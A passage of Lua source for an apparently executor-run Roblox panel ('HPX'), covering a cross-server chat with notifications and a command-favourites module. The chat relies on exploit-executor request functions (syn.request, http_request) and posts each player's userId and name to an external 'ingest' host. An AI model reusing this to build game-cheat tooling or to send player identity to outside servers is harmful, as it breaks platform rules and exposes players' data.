		AnchorPoint = Vector2.new(0.5, 0.5), Size = UDim2.fromScale(14 / 32, 14 / 18),
		ZIndex = notificationSwitch.ZIndex + 1,
	})
	make("UICorner", "Canto", notificationKnob, { CornerRadius = UDim.new(1, 0) })
	make("UIAspectRatioConstraint", "Proporcao", notificationKnob, { AspectRatio = 1, AspectType = Enum.AspectType.FitWithinMaxSize })

	local notificationsEnabled = player:GetAttribute("HPXDrucordNotifications") ~= false
	local function updateNotifications()
		chat:SetAttribute("HPXChatNotificationsEnabled", notificationsEnabled)
		notificationState.Text = notificationsEnabled and "Ligadas" or "Desligadas"
		notificationState.TextColor3 = notificationsEnabled and Color3.fromRGB(85, 220, 143) or Color3.fromRGB(161, 168, 181)
		notificationSwitch.BackgroundColor3 = notificationsEnabled and Color3.fromRGB(29, 165, 91) or Color3.fromRGB(76, 82, 94)
		notificationKnob.Position = UDim2.fromScale(notificationsEnabled and 23 / 32 or 9 / 32, 0.5)
		if not notificationsEnabled then cancelChatNotifications() end
	end
	local function setMenuOpen(open)
		menu.Visible = open
		menuButton.BackgroundTransparency = open and 0 or 1
	end
	if player.GetAttributeChangedSignal then
		connectUI(player:GetAttributeChangedSignal("HPXDrucordNotifications"), function()
			notificationsEnabled = player:GetAttribute("HPXDrucordNotifications") ~= false
			updateNotifications()
		end)
	end
	updateNotifications()
	connectUI(menuButton.Activated, function() setMenuOpen(not menu.Visible) end)
	connectUI(notificationButton.Activated, function()
		notificationsEnabled = player:GetAttribute("HPXDrucordNotifications") == false
		player:SetAttribute("HPXDrucordNotifications", notificationsEnabled)
		updateNotifications()
	end)
	local function pointInside(object, point)
		local position, size = object.AbsolutePosition, object.AbsoluteSize
		return point.X >= position.X and point.X <= position.X + size.X
			and point.Y >= position.Y and point.Y <= position.Y + size.Y
	end
	connectUI(UserInputService.InputBegan, function(event)
		if not menu.Visible then return end
		if event.KeyCode == Enum.KeyCode.Escape then setMenuOpen(false); return end
		if event.UserInputType ~= Enum.UserInputType.MouseButton1 and event.UserInputType ~= Enum.UserInputType.Touch then return end
		local inset = GuiService:GetGuiInset()
		local point = Vector2.new(event.Position.X, event.Position.Y) - inset
		if not pointInside(menu, point) and not pointInside(menuButton, point) then setMenuOpen(false) end
	end)
	local ancestor = chat
	while ancestor do
		local watched = ancestor
		if watched:IsA("GuiObject") then
			connectUI(watched:GetPropertyChangedSignal("Visible"), function()
				if not watched.Visible then setMenuOpen(false) end
			end)
		elseif watched:IsA("ScreenGui") then
			connectUI(watched:GetPropertyChangedSignal("Enabled"), function()
				if not watched.Enabled then setMenuOpen(false) end
			end)
		end
		ancestor = ancestor.Parent
	end
	local function cleanupHeader()
		disposed = true
		cancelChatNotifications()
		for _, connection in ipairs(uiConnections) do connection:Disconnect() end
		table.clear(uiConnections)
		if notificationGui then notificationGui:Destroy(); notificationGui = nil end
		activeNotification = nil
		for sound in pairs(notificationSounds) do
			if sound.Parent then sound:Stop(); sound:Destroy() end
		end
		table.clear(notificationSounds)
	end
	local cleanupEvent = make("BindableEvent", "HPXDrucordCleanup", chat)
	connectUI(cleanupEvent.Event, cleanupHeader)
	connectUI(chat.Destroying, cleanupHeader)

	-- Scale sizes follow the chat itself. Font/gap units exclude inherited UIScale,
	-- which Roblox already applies, to avoid shrinking the content twice.
	local function layoutUnit()
		local inheritedScale = 1
		local ancestor = chat
		while ancestor do
			for _, child in ipairs(ancestor:GetChildren()) do
				if child:IsA("UIScale") then inheritedScale *= child.Scale end
			end
			ancestor = ancestor.Parent
		end
		inheritedScale = math.max(inheritedScale, 0.001)
		local width, height = chat.AbsoluteSize.X / inheritedScale, chat.AbsoluteSize.Y / inheritedScale
		return math.max(0.01, math.min(width / 410, height / 360)), width, height
	end
	local function fitText(object, baseSize, unit)
		object.TextScaled = true
		object.TextWrapped = false
		object.TextTruncate = Enum.TextTruncate.None
		local limit = object:FindFirstChildOfClass("UITextSizeConstraint") or make("UITextSizeConstraint", "LimiteTexto", object)
		limit.MinTextSize = 1
		limit.MaxTextSize = math.max(1, math.floor(baseSize * unit + 0.5))
	end
	local function ensureCorner(object, scale)
		local corner = object:FindFirstChildOfClass("UICorner") or make("UICorner", "Canto", object)
		corner.CornerRadius = UDim.new(scale, 0)
	end
	local layoutQueued = false
	local watchedMessages
	local refreshChatLayout
	local function queueChatLayout()
		if disposed or layoutQueued then return end
		layoutQueued = true
		task.defer(function()
			layoutQueued = false
			if not disposed and chat.Parent then refreshChatLayout() end
		end)
	end
	refreshChatLayout = function()
		if disposed then return end
		local unit, width, height = layoutUnit()
		fitText(titleLabel, 17, unit)
		fitText(onlineLabel, 11, unit)
		fitText(notificationTitle, 12, unit)
		fitText(notificationState, 10, unit)
		-- Matching radii on the parent and banner keep both top corners contained.
		headerCorner.CornerRadius = UDim.new(0.025 * math.min(width, height) / math.max(1, math.min(width, height * HEADER_SCALE)), 0)
		menuStroke.Thickness = unit
		input.AnchorPoint = Vector2.new(0, 0)
		input.Position = UDim2.fromScale(10 / 410, 310 / 360)
		input.Size = UDim2.fromScale(344 / 410, 38 / 360)
		input.TextScaled = false
		input.TextSize = math.max(1, math.floor(12 * unit + 0.5))
		local padding = input:FindFirstChildOfClass("UIPadding") or make("UIPadding", "Padding", input)
		padding.PaddingLeft, padding.PaddingRight = UDim.new(0.03, 0), UDim.new(0.02, 0)
		ensureCorner(input, 0.24)
		send.AnchorPoint = Vector2.new(1, 0)
		send.Position = UDim2.fromScale(400 / 410, 310 / 360)
		send.Size = UDim2.fromScale(38 / 410, 38 / 360)
		ensureCorner(send, 1)
		local sendAspect = send:FindFirstChildOfClass("UIAspectRatioConstraint") or make("UIAspectRatioConstraint", "Proporcao", send)
		sendAspect.AspectRatio, sendAspect.AspectType = 1, Enum.AspectType.FitWithinMaxSize
		local paper = send:FindFirstChild("HPXPaperIcon")
		if paper then paper.Size = UDim2.fromScale(0.74, 0.74) end
		local typingLabel = chat:FindFirstChild("digitando")
		if typingLabel then
			typingLabel.Position = UDim2.fromScale(10 / 410, 284 / 360)
			typingLabel.Size = UDim2.fromScale(390 / 410, 18 / 360)
			typingLabel.TextScaled = false
			typingLabel.TextSize = math.max(1, math.floor(11 * unit + 0.5))
		end
		local viewport = chat:FindFirstChild("Mensagens") or chat:FindFirstChild("messages")
		if not viewport or not viewport:IsA("GuiObject") then return end
		viewport.Position = UDim2.fromScale(10 / 410, 64 / 360)
		viewport.Size = UDim2.fromScale(390 / 410, 214 / 360)
		viewport.ZIndex = baseZ + 1
		if viewport:IsA("ScrollingFrame") then viewport.ScrollBarThickness = math.max(1, math.floor(3 * unit + 0.5)) end
		if watchedMessages ~= viewport then
			watchedMessages = viewport
			connectUI(viewport.ChildAdded, queueChatLayout)
			connectUI(viewport.ChildRemoved, queueChatLayout)
		end
		local list = viewport:FindFirstChildOfClass("UIListLayout")
		if list then list.Padding = UDim.new(0, 7 * unit) end
		-- Wrapped message heights are automatic; their font/padding units follow the
		-- chat size. No fixed frame offsets or scale/canvas feedback loops are used.
		for _, row in ipairs(viewport:GetChildren()) do
			local bubble = row:IsA("Frame") and row:FindFirstChild("Balao")
			if bubble and bubble:IsA("Frame") then
				row.Size, row.AutomaticSize = UDim2.fromScale(0.98, 0), Enum.AutomaticSize.Y
				bubble.Size, bubble.AutomaticSize = UDim2.fromScale(0.9, 0), Enum.AutomaticSize.Y
				bubble.ZIndex = viewport.ZIndex + 1
				ensureCorner(bubble, 0.18)
				local bubblePadding = bubble:FindFirstChildOfClass("UIPadding") or make("UIPadding", "Padding", bubble)
				bubblePadding.PaddingTop, bubblePadding.PaddingBottom = UDim.new(0, 7 * unit), UDim.new(0, 8 * unit)
				bubblePadding.PaddingLeft, bubblePadding.PaddingRight = UDim.new(0.03, 0), UDim.new(0.03, 0)
				local stack = bubble:FindFirstChildOfClass("UIListLayout") or make("UIListLayout", "Lista", bubble)
				stack.SortOrder, stack.Padding = Enum.SortOrder.LayoutOrder, UDim.new(0, 2 * unit)
				for order, name in ipairs({ "Nome", "Texto" }) do
					local label = bubble:FindFirstChild(name)
					if label and label:IsA("TextLabel") then
						label.Size, label.AutomaticSize = UDim2.fromScale(1, 0), Enum.AutomaticSize.Y
						label.LayoutOrder, label.TextScaled = order, false
						label.TextSize = math.max(1, math.floor(12 * unit + 0.5))
						label.ZIndex = bubble.ZIndex + 1
					end
				end
			end
		end
	end
	connectUI(chat:GetPropertyChangedSignal("AbsoluteSize"), queueChatLayout)
	connectUI(input:GetPropertyChangedSignal("AbsolutePosition"), queueChatLayout)
	connectUI(chat.ChildAdded, queueChatLayout)
	refreshChatLayout()

	local notificationEvent = chat:FindFirstChild("HPXDrucordNotification")
	if not notificationEvent or not notificationEvent:IsA("BindableEvent") then
		notificationEvent = make("BindableEvent", "HPXDrucordNotification", chat)
	end
	local function getChatNotificationGui()
		if notificationGui and notificationGui.Parent then return notificationGui end
		local panelGui = chat:FindFirstAncestorWhichIsA("ScreenGui")
		local guiParent = panelGui and panelGui.Parent or player:FindFirstChildOfClass("PlayerGui")
		if not guiParent then return nil end
		notificationGui = make("ScreenGui", "HPXDrucordAlerts", guiParent, {
			DisplayOrder = math.max(300, panelGui and (panelGui.DisplayOrder or 0) + 1 or 300),
			ResetOnSpawn = false, ScreenInsets = Enum.ScreenInsets.CoreUISafeInsets,
			SafeAreaCompatibility = Enum.SafeAreaCompatibility.None,
			ZIndexBehavior = Enum.ZIndexBehavior.Sibling,
		})
		return notificationGui
	end
	-- DRUCORD_NOTIFICATION_RENDERER_BEGIN
	local NOTIFICATION_DURATION = 2
	local NOTIFICATION_LOAD_TIMEOUT = 1.5
	local preloadFinished = false
	local function playMessageSound()
		if not notificationSound or not notificationSound.Parent or not notificationSound.IsLoaded then return false end
		notificationSound:Stop()
		notificationSound.TimePosition = 0
		notificationSound:Play()
		return true
	end
	local function renderMessageNotification(userId, displayName, content, withSound)
		if disposed or player:GetAttribute("HPXDrucordNotifications") == false
			or tostring(userId) == tostring(player.UserId) or not chat.Parent then return end
		local gui = getChatNotificationGui()
		if not gui then return end
		-- A burst keeps the latest message and restarts the cached notification tone.
		if activeNotification and activeNotification.Parent then activeNotification:Destroy() end
		if notificationSound and notificationSound.Parent then notificationSound:Stop(); notificationSound.TimePosition = 0 end
		local color = Color3.fromRGB(105, 153, 255)
		local toast = make("CanvasGroup", "ChatNotification", gui, {
			AnchorPoint = Vector2.new(1, 1), Position = UDim2.fromScale(1.6, 0.97),
			Size = UDim2.fromScale(0.94, 0), AutomaticSize = Enum.AutomaticSize.Y,
			BackgroundColor3 = Color3.fromRGB(0, 0, 0), BackgroundTransparency = 0,
			GroupTransparency = 1, BorderSizePixel = 0,
		})
		activeNotification = toast
		make("UISizeConstraint", "WidthLimit", toast, { MaxSize = Vector2.new(430, math.huge) })
		make("UICorner", "Corner", toast, { CornerRadius = UDim.new(0, 18) })
		local outline = make("UIStroke", "Outline", toast, {
			Color = Color3.new(1, 1, 1), Transparency = 0.3, Thickness = 1.3,
		})
		make("UIGradient", "OutlineGradient", outline, {
			Color = ColorSequence.new({
				ColorSequenceKeypoint.new(0, color), ColorSequenceKeypoint.new(0.5, Color3.new(1, 1, 1)),
				ColorSequenceKeypoint.new(1, color),
			}),
		})
		local icon = make("Frame", "AlertIcon", toast, {
			Size = UDim2.fromOffset(34, 34), Position = UDim2.fromOffset(14, 12),
			BackgroundColor3 = color, BackgroundTransparency = 0.78, BorderSizePixel = 0,
		})
		make("UICorner", "Corner", icon, { CornerRadius = UDim.new(1, 0) })
		make("UIStroke", "Outline", icon, { Color = color, Transparency = 0.35, Thickness = 1.3 })
		make("TextLabel", "Glyph", icon, {
			Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1,
			Text = "!", TextColor3 = color, Font = Enum.Font.GothamBold, TextSize = 24,
		})
		local text = make("Frame", "Content", toast, {
			Position = UDim2.fromOffset(60, 10), Size = UDim2.new(1, -76, 0, 0),
			AutomaticSize = Enum.AutomaticSize.Y, BackgroundTransparency = 1,
		})
		make("UIListLayout", "Layout", text, { SortOrder = Enum.SortOrder.LayoutOrder, Padding = UDim.new(0, 4) })
		make("TextLabel", "Title", text, {
			Size = UDim2.new(1, 0, 0, 20), BackgroundTransparency = 1, LayoutOrder = 1,
			Text = "Drucord", TextColor3 = Color3.new(1, 1, 1), Font = Enum.Font.GothamBold, TextSize = 16,
			TextXAlignment = Enum.TextXAlignment.Left, TextTruncate = Enum.TextTruncate.AtEnd,
		})
		local message = make("TextLabel", "Message", text, {
			Size = UDim2.fromScale(1, 0), AutomaticSize = Enum.AutomaticSize.Y,
			BackgroundTransparency = 1, LayoutOrder = 2,
			Text = tostring(displayName) .. ": " .. tostring(content), TextColor3 = Color3.new(1, 1, 1),
			Font = Enum.Font.Gotham, TextSize = 13, TextWrapped = true,
			TextXAlignment = Enum.TextXAlignment.Left, TextYAlignment = Enum.TextYAlignment.Top,
			TextTruncate = Enum.TextTruncate.AtEnd,
		})
		make("UISizeConstraint", "HeightLimit", message, {
			MaxSize = Vector2.new(math.huge, math.clamp(gui.AbsoluteSize.Y * 0.22, 32, 140)),
		})
		make("Frame", "Spacer", text, { Size = UDim2.new(1, 0, 0, 4), BackgroundTransparency = 1, LayoutOrder = 3 })
		local track = make("Frame", "ProgressTrack", text, {
			Size = UDim2.new(1, 0, 0, 3), BackgroundColor3 = Color3.fromRGB(54, 54, 60),
			BackgroundTransparency = 0.85, BorderSizePixel = 0, LayoutOrder = 4,
		})
		make("UICorner", "Corner", track, { CornerRadius = UDim.new(1, 0) })
		local progress = make("Frame", "Progress", track, {
			Size = UDim2.fromScale(1, 1), BackgroundColor3 = color, BorderSizePixel = 0,
		})
		make("UICorner", "Corner", progress, { CornerRadius = UDim.new(1, 0) })
		make("Frame", "BottomPadding", text, { Size = UDim2.new(1, 0, 0, 8), BackgroundTransparency = 1, LayoutOrder = 5 })
		if withSound then pcall(playMessageSound) end
		TweenService:Create(toast, TweenInfo.new(0.12, Enum.EasingStyle.Quint, Enum.EasingDirection.Out), {
			Position = UDim2.fromScale(0.97, 0.97), GroupTransparency = 0,
		}):Play()
		TweenService:Create(progress, TweenInfo.new(NOTIFICATION_DURATION, Enum.EasingStyle.Linear), { Size = UDim2.fromScale(0, 1) }):Play()
		task.delay(NOTIFICATION_DURATION - 0.12, function()
			if disposed or activeNotification ~= toast or not toast.Parent then return end
			TweenService:Create(toast, TweenInfo.new(0.12, Enum.EasingStyle.Quint, Enum.EasingDirection.In), {
				Position = UDim2.fromScale(1.6, 0.97), GroupTransparency = 1,
			}):Play()
		end)
		task.delay(NOTIFICATION_DURATION, function()
			if activeNotification ~= toast then return end
			activeNotification = nil
			if toast.Parent then toast:Destroy() end
			if notificationSound and notificationSound.Parent then notificationSound:Stop(); notificationSound.TimePosition = 0 end
		end)
	end
	local function showMessageNotification(userId, displayName, content)
		if disposed or player:GetAttribute("HPXDrucordNotifications") == false
			or tostring(userId) == tostring(player.UserId) or not chat.Parent then return end
		local generation = notificationGeneration
		local request = {}
		local delivered = false
		local function deliver(ready)
			if delivered then return end
			delivered = true
			pendingNotifications[request] = nil
			if disposed or generation ~= notificationGeneration or not chat.Parent
				or player:GetAttribute("HPXDrucordNotifications") == false then return end
			renderMessageNotification(userId, displayName, content, ready)
		end
		if notificationSound and notificationSound.IsLoaded then
			deliver(true)
		elseif preloadFinished then
			-- A failed/unavailable sound must never start after a silent popup.
			deliver(false)
		else
			pendingNotifications[request] = deliver
			task.delay(NOTIFICATION_LOAD_TIMEOUT, function() deliver(false) end)
		end
	end
	local function flushPendingNotifications(ready)
		local deliveries = {}
		for _, deliver in pairs(pendingNotifications) do table.insert(deliveries, deliver) end
		for _, deliver in ipairs(deliveries) do deliver(ready) end
	end
	local function prepareMessageSound()
		local sound = make("Sound", "HPXDrucordMessageSound", SoundService, {
			SoundId = "rbxassetid://116421256176747", Volume = 0.65,
			Looped = false, PlayOnRemove = false,
		})
		notificationSound = sound
		notificationSounds[sound] = true
		connectUI(sound.Loaded, function()
			if disposed or notificationSound ~= sound or not sound.Parent then return end
			preloadFinished = true
			flushPendingNotifications(true)
		end)
		preloadFinished = sound.IsLoaded
		if not preloadFinished then
			task.defer(function()
				if disposed or not sound.Parent then return end
				pcall(function() ContentProvider:PreloadAsync({ sound }) end)
				if disposed or notificationSound ~= sound or not sound.Parent then return end
				preloadFinished = true
				flushPendingNotifications(sound.IsLoaded)
			end)
		end
	end
	prepareMessageSound()
	-- DRUCORD_NOTIFICATION_RENDERER_END
	connectUI(notificationEvent.Event, showMessageNotification)
	local function notifyMessage(userId, displayName, content)
		-- Polling always finds the current renderer after the header is updated.
		local event = chat:FindFirstChild("HPXDrucordNotification")
		if event and event:IsA("BindableEvent") then event:Fire(userId, displayName, content) end
	end

	-- DRUCORD_HEADER_END

	-- Keep an existing chat's input, messages and polling; only its header is updated.
	if alreadyBound then return end
	chat:SetAttribute("HPXChatBound", true)

	input.Font = Enum.Font.FredokaOne
	input.TextScaled = false
	input.TextWrapped = false
	input.MultiLine = false
	input.TextSize = 12
	input.TextXAlignment = Enum.TextXAlignment.Left
	input.TextYAlignment = Enum.TextYAlignment.Center
	input.ClearTextOnFocus = false
	input.PlaceholderText = "Digite uma mensagem..."
	input.PlaceholderColor3 = Color3.fromRGB(169, 174, 194)
	input.TextColor3 = Color3.fromRGB(248, 249, 255)
	local inputPadding = input:FindFirstChildOfClass("UIPadding") or Instance.new("UIPadding")
	inputPadding.PaddingLeft = UDim.new(0.03, 0)
	inputPadding.PaddingRight = UDim.new(0.02, 0)
	inputPadding.Parent = input
	local inputCorner = input:FindFirstChildOfClass("UICorner") or Instance.new("UICorner")
	inputCorner.CornerRadius = UDim.new(0.24, 0)
	inputCorner.Parent = input

	if send:IsA("ImageButton") then
		send.ImageTransparency = 1
		local icon = send:FindFirstChild("HPXPaperIcon") or Instance.new("ImageLabel")
		icon.Name = "HPXPaperIcon"
		icon.BackgroundTransparency = 1
		icon.Image = "rbxassetid://93003913676840"
		icon.ImageColor3 = Color3.fromRGB(10, 35, 20)
		icon.ScaleType = Enum.ScaleType.Fit
		icon.AnchorPoint = Vector2.new(0.5, 0.5)
		icon.Position = UDim2.fromScale(0.5, 0.5)
		icon.Size = UDim2.fromScale(0.74, 0.74)
		icon.ZIndex = send.ZIndex + 1
		icon.Parent = send
	end
	local sendCorner = send:FindFirstChildOfClass("UICorner") or Instance.new("UICorner")
	sendCorner.CornerRadius = UDim.new(1, 0)
	sendCorner.Parent = send

	local typing = chat:FindFirstChild("digitando") or Instance.new("TextLabel")
	typing.Name = "digitando"
	typing.BackgroundTransparency = 1
	typing.Position = UDim2.fromScale(10 / 410, 284 / 360)
	typing.Size = UDim2.fromScale(390 / 410, 18 / 360)
	typing.Text = ""
	typing.TextColor3 = Color3.fromRGB(180, 185, 205)
	typing.Font = Enum.Font.GothamMedium
	typing.TextScaled = false
	typing.TextWrapped = false
	typing.TextTruncate = Enum.TextTruncate.AtEnd
	typing.TextSize = 11
	typing.TextXAlignment = Enum.TextXAlignment.Left
	typing.ZIndex = baseZ + 2
	typing.Parent = chat

	local messages = chat:FindFirstChild("Mensagens") or Instance.new("ScrollingFrame")
	messages.Name = "Mensagens"
	messages.BackgroundTransparency = 1
	messages.BorderSizePixel = 0
	messages.Position = UDim2.fromScale(10 / 410, 64 / 360)
	messages.Size = UDim2.fromScale(390 / 410, 214 / 360)
	messages.AutomaticCanvasSize = Enum.AutomaticSize.Y
	messages.CanvasSize = UDim2.new()
	messages.ScrollBarThickness = 3
	messages.ScrollBarImageColor3 = Color3.fromRGB(116, 128, 163)
	messages.ClipsDescendants = true
	messages.ZIndex = baseZ + 1
	messages.Parent = chat

	refreshChatLayout()

	local layout = messages:FindFirstChildOfClass("UIListLayout") or Instance.new("UIListLayout")
	layout.Padding = UDim.new(0, 7 * layoutUnit())
	layout.SortOrder = Enum.SortOrder.LayoutOrder
	layout.HorizontalAlignment = Enum.HorizontalAlignment.Left
	layout.Parent = messages

	local http = (type(request) == "function" and request)
		or (type(http_request) == "function" and http_request)
		or (syn and type(syn.request) == "function" and syn.request)
	local token
	local seen = {}
	local focused = false
	local displayed = {}
	local messageOrder = 0
	local historyLoaded = false
	local writing = " est" .. utf8.char(225) .. " digitando..."
	local writingPlural = " est" .. utf8.char(227) .. "o digitando..."

	local function api(method, path, body, authorized)
		if not http then return nil, 0 end
		local headers = { ["Content-Type"] = "application/json" }
		if authorized and token then headers.Authorization = "Bearer " .. token end
		local options = {
			Url = "https://hpx-ingest-7f2a.gracildaalves8.chatgpt.site" .. path,
			Method = method,
			Headers = headers,
			Timeout = 10,
		}
		if body then options.Body = HttpService:JSONEncode(body) end
		local ok, response = pcall(http, options)
		if not ok or type(response) ~= "table" then return nil, 0 end
		local code = tonumber(response.StatusCode or response.Status) or 0
		local decoded, data = pcall(HttpService.JSONDecode, HttpService, response.Body or "")
		return decoded and data or nil, code
	end

	local function ensureSession()
		if token then return true end
		if not http then return false end
		local data, code = api("POST", "/api/presence/session", {
			userId = tostring(player.UserId), username = player.Name, displayName = player.DisplayName,
		}, false)
		if code == 201 and type(data) == "table" and type(data.token) == "string" then
			token = data.token
			return true
		end
		return false
	end

	local function nameColor(userId)
		local hue = (tonumber(userId) or 0) % 360 / 360
		return Color3.fromHSV(hue, 0.48, 1)
	end

	local function scrollToBottom()
		task.defer(function()
			if messages.Parent then
				messages.CanvasPosition = Vector2.new(0, math.max(0, messages.AbsoluteCanvasSize.Y))
			end
		end)
	end
	layout:GetPropertyChangedSignal("AbsoluteContentSize"):Connect(scrollToBottom)

	local function addMessage(userId, displayName, content)
		messageOrder += 1
		local row = Instance.new("Frame")
		row.Name = "Mensagem"
		row.LayoutOrder = messageOrder
		row.BackgroundTransparency = 1
		row.Size = UDim2.fromScale(0.98, 0)
		row.AutomaticSize = Enum.AutomaticSize.Y
		row.Parent = messages

		local bubble = Instance.new("Frame")
		bubble.Name = "Balao"
		bubble.BackgroundColor3 = Color3.fromRGB(48, 54, 77)
		bubble.BackgroundTransparency = 0.1
		bubble.BorderSizePixel = 0
		bubble.Size = UDim2.fromScale(0.9, 0)
		bubble.AutomaticSize = Enum.AutomaticSize.Y
		bubble.ZIndex = messages.ZIndex + 1
		bubble.Parent = row
		local bubbleCorner = Instance.new("UICorner")
		bubbleCorner.CornerRadius = UDim.new(0.18, 0)
		bubbleCorner.Parent = bubble
		local padding = Instance.new("UIPadding")
		padding.PaddingTop = UDim.new(0, 7 * layoutUnit())
		padding.PaddingBottom = UDim.new(0, 8 * layoutUnit())
		padding.PaddingLeft = UDim.new(0.03, 0)
		padding.PaddingRight = UDim.new(0.03, 0)
		padding.Parent = bubble
		local stack = Instance.new("UIListLayout")
		stack.Padding = UDim.new(0, 2 * layoutUnit())
		stack.SortOrder = Enum.SortOrder.LayoutOrder
		stack.Parent = bubble

		local name = Instance.new("TextLabel")
		name.Name = "Nome"
		name.BackgroundTransparency = 1
		name.Size = UDim2.fromScale(1, 0)
		name.AutomaticSize = Enum.AutomaticSize.Y
		name.Text = tostring(displayName)
		name.TextColor3 = nameColor(userId)
		name.Font = Enum.Font.FredokaOne
		name.TextScaled = false
		name.TextSize = 12
		name.TextXAlignment = Enum.TextXAlignment.Left
		name.ZIndex = bubble.ZIndex + 1
		name.Parent = bubble

		local body = Instance.new("TextLabel")
		body.Name = "Texto"
		body.BackgroundTransparency = 1
		body.Size = UDim2.fromScale(1, 0)
		body.AutomaticSize = Enum.AutomaticSize.Y
		body.Text = tostring(content)
		body.TextWrapped = true
		body.TextColor3 = Color3.fromRGB(235, 238, 249)
		body.Font = Enum.Font.GothamMedium
		body.TextScaled = false
		body.TextSize = 12
		body.TextXAlignment = Enum.TextXAlignment.Left
		body.TextYAlignment = Enum.TextYAlignment.Top
		body.ZIndex = bubble.ZIndex + 1
		body.Parent = bubble

		table.insert(displayed, row)
		if #displayed > 80 then table.remove(displayed, 1):Destroy() end
		queueChatLayout()
		scrollToBottom()
	end

	local function refresh()
		if not token then return end
		local count = api("GET", "/api/presence/count", nil, true)
		if onlineLabel and type(count) == "table" and type(count.online) == "number" then
			onlineLabel.Text = "Participantes: " .. tostring(count.online)
		end
		local data = api("GET", "/api/chat/messages", nil, true)
		if type(data) == "table" and type(data.messages) == "table" then
			for _, item in ipairs(data.messages) do
				if not seen[item.id] then
					seen[item.id] = true
					addMessage(item.userId, item.displayName, item.message)
					if historyLoaded then notifyMessage(item.userId, item.displayName, item.message) end
				end
			end
			historyLoaded = true
		end
		local state = api("GET", "/api/chat/typing", nil, true)
		if type(state) == "table" and type(state.users) == "table" and (not focused or not input.Text:match("%S")) then
			local names = {}
			for _, user in ipairs(state.users) do table.insert(names, tostring(user.displayName)) end
			if #names == 1 then
				typing.Text = names[1] .. writing
			elseif #names > 1 then
				typing.Text = table.concat(names, " e ") .. writingPlural
			else
				typing.Text = ""
			end
		end
	end

	local typingRevision = 0
	local lastTypingSent = 0
	local function updateTyping()
		typingRevision += 1
		local revision = typingRevision
		local hasText = input.Text:match("%S") ~= nil
		typing.Text = focused and hasText and (player.DisplayName .. writing) or ""
		if typing.Text ~= "" then
			task.delay(2.5, function()
				if typingRevision == revision then typing.Text = "" end
			end)
		end
		if token and focused and hasText and os.clock() - lastTypingSent >= 2 then
			lastTypingSent = os.clock()
			task.spawn(function() api("POST", "/api/chat/typing", { typing = true }, true) end)
		end
	end

	input.Focused:Connect(function()
		focused = true
		updateTyping()
	end)
	input:GetPropertyChangedSignal("Text"):Connect(updateTyping)

	local function submit()
		local content = input.Text:sub(1, 300)
		if not content:match("%S") then return end
		if http then
			if not ensureSession() then
				typing.Text = "Sem conexão com o chat. Tente novamente."
				return
			end
			local data, code = api("POST", "/api/chat/messages", { message = content }, true)
			if code ~= 201 or not data then
				typing.Text = type(data) == "table" and data.error or "Falha ao enviar. Tente novamente."
				return
			end
			seen[data.id] = true
		end
		input.Text = ""
		typing.Text = ""
		addMessage(player.UserId, player.DisplayName, content)
	end

	input.FocusLost:Connect(function(enterPressed)
		focused = false
		updateTyping()
		if enterPressed then submit() end
		if token then task.spawn(function() api("POST", "/api/chat/typing", { typing = false }, true) end) end
	end)
	send.Activated:Connect(submit)

	local incoming = chat:FindFirstChild("HPXMensagemRecebida") or Instance.new("BindableEvent")
	incoming.Name = "HPXMensagemRecebida"
	incoming.Parent = chat
	incoming.Event:Connect(function(userId, displayName, content)
		addMessage(userId, displayName, content)
		notifyMessage(userId, displayName, content)
	end)

	if http then
		task.spawn(function()
			while chat.Parent do
				if ensureSession() then refresh() end
				task.wait(3)
			end
			if token then api("POST", "/api/presence/end", {}, true) end
		end)
		task.spawn(function()
			while chat.Parent do
				task.wait(30)
				if token then
					local _, code = api("POST", "/api/presence/heartbeat", {}, true)
					if code == 401 then token = nil end
				end
			end
		end)
	end

end
local function KUSMO_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.Movimento.ComandosHPX
    local script = Instance.new("LocalScript")
    script.Name = "ComandosHPX"
    script.Parent = Converted["_Movimento"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	local UIS=game:GetService("UserInputService")
	local ReplicatedStorage=game:GetService("ReplicatedStorage")
	local main=script.Parent.Parent
	local panel=main.configUS.Favoritos
	local favorites,commands={},{}
	local gold=Color3.fromRGB(255,205,80)
	local gray=Color3.fromRGB(184,185,196)
	_G.HPX_Atalhos=_G.HPX_Atalhos or {}
	local remote=ReplicatedStorage:FindFirstChild("HPX_CommandPrefs")
	local saved={favorites={},shortcuts={}}
	local persistent=false
	if remote then
	 local ok,data,ready=pcall(function() return remote:InvokeServer("Load") end)
	 if ok and type(data)=="table" then
	  saved=data
	  persistent=ready==true
	 end
	end
	if not persistent then panel.Dica.Text="Favoritos só nesta sessão" end
	local loading=true
	local function save()

	 if loading then return end if not remote then return end
	 local ids,shortcuts={},{}
	 for _,cmd in ipairs(favorites) do table.insert(ids,cmd:GetAttribute("ComandoId")) end
	 for id,cmd in pairs(commands) do local key=cmd:GetAttribute("Tecla"); if type(key)=="string" and key~="" then shortcuts[id]=key end end
	 task.spawn(function() pcall(function() remote:InvokeServer("Save",{favorites=ids,shortcuts=shortcuts}) end) end)
	end
	local slotKeys = {}
	for i=1,4 do slotKeys[i]=panel.Lista["Favorito"..i].Tecla end
	local function draw()
	 for _,cmd in commands do
	  local selected = table.find(favorites,cmd) ~= nil
	  cmd:SetAttribute("Favorito",selected)
	  cmd.Favoritar.Text = selected and "?" or "?"
	  cmd.Favoritar.TextColor3 = selected and gold or gray
	 end
	 panel.Contagem.Text=#favorites.." / 4"
	 for i=1,4 do
	  local slot=panel.Lista["Favorito"..i]; local cmd=favorites[i]; local key=slotKeys[i]
	  slot.Estrela.Text=cmd and "?" or "?"; slot.Estrela.TextColor3=cmd and gold or Color3.fromRGB(127,128,137)
	  slot.Titulo.Text=cmd and cmd.Titulo.Text or "Livre"; slot.Titulo.TextColor3=cmd and Color3.new(1,1,1) or Color3.fromRGB(150,150,160)
	  key.Visible=cmd~=nil
	  if not key:IsFocused() then key.Text=cmd and (cmd:GetAttribute("Tecla") or "") or ""; key.PlaceholderText="—" end
	  key.TextColor3=cmd and Color3.new(1,1,1) or Color3.fromRGB(120,120,130)
	  slot.BackgroundColor3=cmd and cmd.BackgroundColor3 or Color3.fromRGB(23,23,27); slot.AutoButtonColor=cmd~=nil
	 end
	end
	local function favorite(cmd)
	 local index=table.find(favorites,cmd); local star=cmd.Favoritar
	 if index then table.remove(favorites,index)
	 elseif #favorites<4 then table.insert(favorites,cmd)
	 else star.Text="4/4"; task.delay(1.5,function() if star.Parent and star.Text=="4/4" then star.Text="?" end end); return end
	 cmd:SetAttribute("Favorito",index==nil); draw(); save()
	end
